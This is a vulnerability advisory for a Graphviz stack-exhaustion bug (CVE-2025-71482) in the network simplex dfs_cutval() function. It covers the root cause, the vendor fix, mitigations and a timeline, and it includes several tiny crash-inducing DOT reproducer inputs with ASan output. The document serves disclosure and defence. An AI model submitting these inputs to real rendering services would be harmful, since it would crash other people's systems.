# Graphviz: Uncontrolled Recursion in `dfs_cutval()` (Network Simplex)

- **Advisory ID:** MCSAID-2025-019
- **CVE ID:** [CVE-2025-71482](https://www.cve.org/CVERecord?id=CVE-2025-71482)
- **Reported:** 2025-10-29
- **Published:** 2026-12-22
- **Severity:** Medium (CVSS 5.5 – CVSS:3.1/AV:L/AC:L/PR:N/UI:R/S:U/C:N/I:N/A:H)
- **CVSS 4.0:** 6.8 (CVSS:4.0/AV:L/AC:L/AT:N/PR:N/UI:P/VC:N/VI:N/VA:H/SC:N/SI:N/SA:N)
- **Vulnerability type:** Uncontrolled recursion (stack exhaustion) leading to denial of service
- **Current state:** Fix released by vendor in Graphviz 14.1.3
- **Exploitation:** Easy, not seen in the wild
- **Software:** [Graphviz](https://gitlab.com/graphviz/graphviz)
- **CWE:** [CWE-674: Uncontrolled Recursion](https://cwe.mitre.org/data/definitions/674.html)
- **Discovered by:** Vlatko Kosturjak of Marlink Cyber

---

## Summary

Graphviz before 14.1.3 contains an uncontrolled recursion in the network simplex implementation used by the `dot` layout engine. `dfs_cutval()` (`lib/common/ns.c`) walks the spanning tree of the graph recursively, one stack frame per tree edge, without any depth limit. A tiny DOT file with a very large `minlen` edge attribute produces a spanning tree that is deep enough to exhaust the stack, crashing `dot` and applications that use `libgvc`.

---

## Affected Versions

| Version | Status |
|---------|--------|
| Graphviz < 14.1.3 | Vulnerable |
| git master at commit `730974fb9ac4` (tested) | Vulnerable |
| Graphviz 14.1.3 and later | Fixed |

The CVE record lists all Graphviz versions before 14.1.3 as affected. Whether a given input overflows the stack depends on the stack size limit and the size of the stack frames of the build (sanitizer and debug builds overflow earlier). The five reports grouped under this CVE all end in the same recursion and are resolved by the same commit.

---

## Impact

An attacker who can get a crafted DOT file processed by the `dot` layout engine can crash the process through stack exhaustion. For the `dot` command line tool this aborts the rendering job; for applications that perform layout in-process through `libgvc`, the whole application terminates (denial of service). No memory corruption beyond the stack overflow is involved.

---

## Exploitation

Exploitation requires that a victim, or an automated service, lays out an attacker-supplied graph with the `dot` layout engine (the default engine of the `dot` command). No special command-line options, privileges or configuration are needed. The smallest reproducer is 50 bytes long.

Typical exposure points are services and tools that render user-supplied DOT: documentation generators, wiki and issue-tracker plugins, CI pipelines, diagram-as-code tooling and any application that calls `gvLayout()`/`gvLayoutJobs()` from `libgvc` on untrusted input. We are not aware of exploitation in the wild.

---

## Details

### Root cause

After network simplex has found a feasible spanning tree, the cut values of all tree edges are initialised by a depth-first walk over the tree:

`lib/common/ns.c` ([Graphviz 14.1.2, lines 1067–1079](https://gitlab.com/graphviz/graphviz/-/blob/14.1.2/lib/common/ns.c#L1067-L1079)):

```c
static void dfs_cutval(node_t * v, edge_t * par)
{
    edge_t *e;

    for (int i = 0; (e = ND_tree_out(v).list[i]); i++)
        if (e != par)
            dfs_cutval(aghead(e), e);
    for (int i = 0; (e = ND_tree_in(v).list[i]); i++)
        if (e != par)
            dfs_cutval(agtail(e), e);
    if (par)
        x_cutval(par);
}
```

The function calls itself once for every tree edge on the path from the root, so the recursion depth equals the depth of the spanning tree. Nothing bounds that depth, and the tree is derived directly from the input graph. The reproducers use an edge with a very large `minlen` (30000 or 60000), which yields a spanning tree deep enough for the recursion to run past the end of the stack.

Upstream had already converted other recursive walks of the network simplex code to iterative form in earlier commits; `dfs_cutval()` was the remaining recursive function reached by these inputs.

### Proof of Concept

The issue was found by fuzzing the `dot` layout engine. The minimized crashing input (`crash_07.dot`, reported in [#2749](https://gitlab.com/graphviz/graphviz/-/issues/2749)):

```dot
digraph{0[0=0]{{0[0=<>]}}[0=<>]0->2[minlen=60000]}
```

The exact bytes of the input can be recreated from the base64 encoding attached to the report:

```bash
base64 -d > crash_07.dot <<'EOF'
ZGlncmFwaHswWzA9MF17ezBbMD08Pl19fVswPTw+XTAtPjJbbWlubGVuPTYwMDAwXX0=
EOF
```

Command used to reproduce (ASan build of `dot`):

```bash
ASAN_OPTIONS='abort_on_error=1:symbolize=1:detect_leaks=0' LSAN_OPTIONS='detect_leaks=0' /htp/graphviz/graphviz-git/cmd/dot/.libs/dot_static -Kdot -Tdot /htp/graphviz/graphviz/afl/crashes/dedup/min/crash_07.dot
```

### ASan output

The recursion repeats until the stack guard page is hit (trace shortened):

```
AddressSanitizer:DEADLYSIGNAL
=================================================================
==2018981==ERROR: AddressSanitizer: stack-overflow on address 0x7ffdf3875ff8 (pc 0x576e564554c4 bp 0x7ffdf3876000 sp 0x7ffdf3876000 T0)
    #0 0x576e564554c4 in dfs_cutval /htp/graphviz/graphviz-git/lib/common/ns.c:1068
    #1 0x576e564555f4 in dfs_cutval /htp/graphviz/graphviz-git/lib/common/ns.c:1073
    #2 0x576e56455724 in dfs_cutval /htp/graphviz/graphviz-git/lib/common/ns.c:1076
    #3 0x576e564555f4 in dfs_cutval /htp/graphviz/graphviz-git/lib/common/ns.c:1073
    #4 0x576e56455724 in dfs_cutval /htp/graphviz/graphviz-git/lib/common/ns.c:1076
    #5 0x576e564555f4 in dfs_cutval /htp/graphviz/graphviz-git/lib/common/ns.c:1073
    #6 0x576e56455724 in dfs_cutval /htp/graphviz/graphviz-git/lib/common/ns.c:1076
    #7 0x576e564555f4 in dfs_cutval /htp/graphviz/graphviz-git/lib/common/ns.c:1073
    [... 235 more dfs_cutval frames omitted ...]
    #243 0x576e564555f4 in dfs_cutval /htp/graphviz/graphviz-git/lib/common/ns.c:1073
    #244 0x576e56455724 in dfs_cutval /htp/graphviz/graphviz-git/lib/common/ns.c:1076
    #245 0x576e564555f4 in dfs_cutval /htp/graphviz/graphviz-git/lib/common/ns.c:1073
    #246 0x576e56455724 in dfs_cutval /htp/graphviz/graphviz-git/lib/common/ns.c:1076

SUMMARY: AddressSanitizer: stack-overflow /htp/graphviz/graphviz-git/lib/common/ns.c:1068 in dfs_cutval
==2018981==ABORTING
```

### Additional reproducers

The following reports are tracked under the same CVE record and are resolved by the same fix:

| Issue | ASan summary (as reported) |
|-------|----------------------------|
| [#2749](https://gitlab.com/graphviz/graphviz/-/issues/2749) | `stack-overflow lib/common/ns.c:1068 in dfs_cutval` |
| [#2743](https://gitlab.com/graphviz/graphviz/-/issues/2743) | `stack-overflow lib/common/ns.c:1068 in dfs_cutval` |
| [#2751](https://gitlab.com/graphviz/graphviz/-/issues/2751) | `stack-overflow lib/common/ns.c:1068 in dfs_cutval` |
| [#2752](https://gitlab.com/graphviz/graphviz/-/issues/2752) | `stack-overflow lib/common/ns.c:1068 in dfs_cutval` |
| [#2782](https://gitlab.com/graphviz/graphviz/-/issues/2782) | `stack-overflow lib/common/ns.c:1076 in dfs_cutval` |

Input from [#2743](https://gitlab.com/graphviz/graphviz/-/issues/2743):

```dot
digraph{0[0=0]{0[0=0]{0[0=0l=0]}}[0=0]0->2[0=<>minlen=60000l=<>]}
```

Input from [#2751](https://gitlab.com/graphviz/graphviz/-/issues/2751):

```dot
digraph{0[0=0]{0[0=<>]{0[0=0l=<>0=0]}}{0[0=0l=<>0=0]{0[0=<>]}}[0=0]0->2[0=<<>>minlen=60000l=<<>>]}
```

Input from [#2752](https://gitlab.com/graphviz/graphviz/-/issues/2752):

```dot
digraph{0[0=0]{0[0=0]{0[0=0]}}[0=0]0->2[label=<<>>minlen=30000l=<>]}
```

The input from #2743 additionally triggers a one-byte heap overflow when the result is written in DOT format; that defect is tracked separately as CVE-2025-71483 ([MCSAID-2025-020](./MCSAID-2025-020-graphviz-heap-out-of-bounds-write-agstrcanon-bytes.md)).

Build and test platform: Ubuntu 24.04.3, Graphviz git master (commit `730974fb9ac4`), `dot_static` built with `-fsanitize=address`. Line numbers in the sanitizer output refer to that commit and can differ from the release source excerpts shown above.

---

## Mitigations

`dfs_cutval()` was rewritten to use an explicit, heap-allocated stack of pending `(node, parent edge, edge index)` states instead of recursion, so the depth of the spanning tree is no longer limited by the size of the call stack. The 14.1.3 changelog describes the change as: "Further parts of the network simplex algorithm have been rewritten in a non-recursive style. This allows processing larger graphs that previously caused stack overflows. #2782".

- Upstream fix: [`f13493ea17a3`](https://gitlab.com/graphviz/graphviz/-/commit/f13493ea17a3094f81176be5a5dfbb9ce2869ea1) – common: rewrite 'dfs_cutval' to be non-recursive
- Released in [Graphviz 14.1.3](https://gitlab.com/graphviz/graphviz/-/releases/14.1.3) (2026-03-02)

---

## Recommendations

- Upgrade to Graphviz 14.1.3 or later, or backport the upstream fix listed above.
- Enforce CPU time and memory limits on layout jobs for untrusted graphs; very large `minlen` values remain expensive to lay out even when they no longer overflow the stack.
- Do not run unpatched versions of `dot` (or applications embedding `libgvc`) on DOT files from untrusted sources.
- Where untrusted graphs must be rendered (web services, documentation and CI pipelines, wiki or chat integrations), run the layout in a separate, sandboxed and resource-limited process so that a crash or memory corruption cannot affect the calling application.

---

## Timeline

- 2025-10-29 – Vulnerability reported to the Graphviz maintainers (GitLab issues #2743, #2749, #2751, #2752, #2782)
- 2026-02-27 – Fix committed upstream (`f13493ea`); issues #2749, #2751, #2752, #2782 closed
- 2026-02-28 – Issue #2743 closed
- 2026-03-02 – Graphviz 14.1.3 released with the fix
- 2026-12-17 – CVE-2025-71482 published (CNA: VulnCheck)
- 2026-12-22 – Public advisory released

---

## References

- GitLab issue: [#2743 – AddressSanitizer: stack-overflow lib/common/ns.c:1068 in dfs_cutval](https://gitlab.com/graphviz/graphviz/-/issues/2743)
- GitLab issue: [#2749 – AddressSanitizer: stack-overflow lib/common/ns.c:1068 in dfs_cutval](https://gitlab.com/graphviz/graphviz/-/issues/2749)
- GitLab issue: [#2751 – AddressSanitizer: stack-overflow lib/common/ns.c:1068 in dfs_cutval](https://gitlab.com/graphviz/graphviz/-/issues/2751)
- GitLab issue: [#2752 – AddressSanitizer: stack-overflow lib/common/ns.c:1068 in dfs_cutval](https://gitlab.com/graphviz/graphviz/-/issues/2752)
- GitLab issue: [#2782 – AddressSanitizer: stack-overflow lib/common/ns.c:1076 in dfs_cutval](https://gitlab.com/graphviz/graphviz/-/issues/2782)
- Upstream fix: [common: rewrite 'dfs_cutval' to be non-recursive](https://gitlab.com/graphviz/graphviz/-/commit/f13493ea17a3094f81176be5a5dfbb9ce2869ea1)
- Release: [Graphviz 14.1.3](https://gitlab.com/graphviz/graphviz/-/releases/14.1.3)
- CVE record: [CVE-2025-71482](https://www.cve.org/CVERecord?id=CVE-2025-71482)
- VulnCheck advisory: [Graphviz before 14.1.3 Uncontrolled Recursion via dfs_cutval in ns.c](https://www.vulncheck.com/advisories/graphviz-before-14.1.3-uncontrolled-recursion-via-dfs-cutval-in-ns-c)
- Marlink Cyber Security Advisory: [MCSAID-2025-019](https://github.com/marlinkcyber/advisories/blob/main/advisories/MCSAID-2025-019-graphviz-uncontrolled-recursion-dfs-cutval.md)
- Software: [Graphviz](https://gitlab.com/graphviz/graphviz)
